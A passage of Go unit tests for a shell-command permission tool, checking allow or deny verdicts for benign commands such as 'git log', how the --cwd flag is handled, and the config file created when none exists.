		verdict, reason := decide(t, home, cwd, ModeDefault, "cd /tmp && git log")

		_ = verdict
		_ = reason

		result := runTool(t, home, cwd, "", "--decide", "cd /tmp && git log", "--cwd", cwd, "--mode", ModeDefault)
		if result.code != 0 {
			t.Fatalf("exit = %d, stderr: %s", result.code, result.stderr)
		}
		if !strings.Contains(result.stdout, "verdict: allow") {
			t.Errorf("stdout = %q, want allow without the wrapper flag", result.stdout)
		}
	})

	t.Run("relative cwd resolves", func(t *testing.T) {
		result := runTool(t, home, home, "", "--decide", "echo hi > notes.txt", "--cwd", "work", "--mode", ModeDefault)
		if result.code != 0 {
			t.Fatalf("exit = %d, stderr: %s", result.code, result.stderr)
		}
		if !strings.Contains(result.stdout, "verdict: allow") {
			t.Errorf("stdout = %q, want allow with relative --cwd", result.stdout)
		}
	})
}

func TestCwdFlagOverridesProcessDirectory(t *testing.T) {
	home, cwd := fixtureHome(t)

	result := runTool(t, home, home, "", "--dump-rules", "--cwd", cwd)
	if result.code != 0 {
		t.Fatalf("exit = %d, stderr: %s", result.code, result.stderr)
	}
	if !strings.Contains(result.stdout, "  "+cwd+"\n") {
		t.Errorf("dump-rules does not list --cwd %s as a root:\n%s", cwd, result.stdout)
	}
}

func TestMissingConfigKeepsGitWrapper(t *testing.T) {
	home := t.TempDir()
	cwd := filepath.Join(home, "work")
	if err := os.MkdirAll(cwd, 0o755); err != nil {
		t.Fatal(err)
	}

	result := runTool(t, home, cwd, "",
		"--decide", "cd /tmp && git log", "--cwd", cwd, "--mode", ModeDefault, "--git-wrapper", "git-in.sh")
	if result.code != 0 {
		t.Fatalf("exit = %d, stderr: %s", result.code, result.stderr)
	}
	if !strings.Contains(result.stdout, "verdict: deny") || !strings.Contains(result.stdout, "git-in.sh /tmp log") {
		t.Errorf("stdout = %q, want the wrapper suggestion with a freshly created config", result.stdout)
	}

	data, err := os.ReadFile(ConfigPath(home))
	if err != nil || strings.TrimSpace(string(data)) != "{}" {
		t.Errorf("created config = %q (%v), want {}", data, err)
	}
}
